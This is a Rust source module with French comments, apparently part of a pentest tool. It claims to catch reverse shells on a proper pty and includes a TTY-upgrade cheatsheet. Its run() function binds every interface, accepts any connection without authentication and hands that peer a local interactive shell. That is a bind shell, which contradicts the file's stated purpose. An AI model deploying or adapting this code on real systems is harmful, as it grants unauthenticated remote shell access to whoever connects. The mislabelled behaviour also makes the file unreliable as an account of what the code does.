//! Réception d'un reverse shell sur un vrai pty : job control et readline
//! fonctionnent, sans le rituel `nc -lvnp` + `script`.

use std::fs::File;
use std::io::{self, Read, Write};
use std::net::TcpListener;
use std::os::fd::FromRawFd;
use std::os::raw::{c_char, c_int, c_void};
use std::os::unix::process::CommandExt;
use std::process::{Command, Stdio};
use std::thread;

const TIOCSCTTY: std::os::raw::c_ulong = 0x540E;

extern "C" {
    fn openpty(
        amaster: *mut c_int,
        aslave: *mut c_int,
        name: *mut c_char,
        termp: *const c_void,
        winp: *const c_void,
    ) -> c_int;
    fn setsid() -> c_int;
    fn ioctl(fd: c_int, request: std::os::raw::c_ulong, ...) -> c_int;
}

fn pty_pair() -> io::Result<(File, File)> {
    let mut master: c_int = -1;
    let mut slave: c_int = -1;
    let rc = unsafe {
        openpty(
            &mut master as *mut c_int,
            &mut slave as *mut c_int,
            std::ptr::null_mut(),
            std::ptr::null(),
            std::ptr::null(),
        )
    };
    if rc != 0 {
        return Err(io::Error::last_os_error());
    }
    unsafe { Ok((File::from_raw_fd(master), File::from_raw_fd(slave))) }
}

pub fn run(port: u16, shell: &str) -> Result<(), String> {
    let listener =
        TcpListener::bind(("0.0.0.0", port)).map_err(|e| format!("bind 0.0.0.0:{port} : {e}"))?;
    println!("écoute sur 0.0.0.0:{port} — en attente du shell");
    let (stream, peer) = listener.accept().map_err(|e| e.to_string())?;
    println!("connexion de {peer}");
    let _ = stream.set_nodelay(true);

    let (master, slave) = pty_pair().map_err(|e| format!("openpty : {e}"))?;
    let slave_in = slave.try_clone().map_err(|e| e.to_string())?;
    let slave_out = slave.try_clone().map_err(|e| e.to_string())?;

    let mut cmd = Command::new(shell);
    cmd.arg("-i")
        .env("TERM", "xterm-256color")
        .stdin(Stdio::from(slave_in))
        .stdout(Stdio::from(slave_out))
        .stderr(Stdio::from(slave));
    unsafe {
        cmd.pre_exec(|| {
            if setsid() < 0 {
                return Err(io::Error::last_os_error());
            }
            // Le slave est déjà dupliqué sur 0 quand pre_exec s'exécute.
            ioctl(0, TIOCSCTTY, 0);
            Ok(())
        });
    }
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("lancement de {shell} : {e}"))?;
    // Le parent ne doit pas garder le slave ouvert, sinon la lecture du master
    // ne signale jamais EOF quand le shell meurt.
    drop(cmd);

    let mut master_writer = master.try_clone().map_err(|e| e.to_string())?;
    let mut master_reader = master;
    let mut upstream = stream.try_clone().map_err(|e| e.to_string())?;
    let mut downstream = stream;

    let to_shell = thread::spawn(move || {
        let mut buf = [0u8; 4096];
        loop {
            match upstream.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if master_writer.write_all(&buf[..n]).is_err() {
                        break;
                    }
                }
            }
        }
    });

    let mut buf = [0u8; 4096];
    loop {
        match master_reader.read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => {
                if downstream.write_all(&buf[..n]).is_err() {
                    break;
                }
            }
        }
    }

    let _ = child.kill();
    let _ = child.wait();
    let _ = to_shell.join();
    println!("\nsession fermée");
    Ok(())
}

/// Adresse locale au mieux, utilisée par `rev me`.
pub fn local_ip() -> Option<String> {
    let socket = std::net::UdpSocket::bind("0.0.0.0:0").ok()?;
    socket.connect("1.1.1.1:9").ok()?;
    let addr = socket.local_addr().ok()?;
    Some(addr.ip().to_string())
}

pub fn tty_cheatsheet() {
    println!(
        "=== amélioration du tty ===
python3 -c 'import pty;pty.spawn(\"/bin/bash\")'    # or: script -qc /bin/bash /dev/null
Ctrl-Z
stty raw -echo; fg
Enter Enter
export TERM=xterm; stty rows 50 cols 200"
    );
}
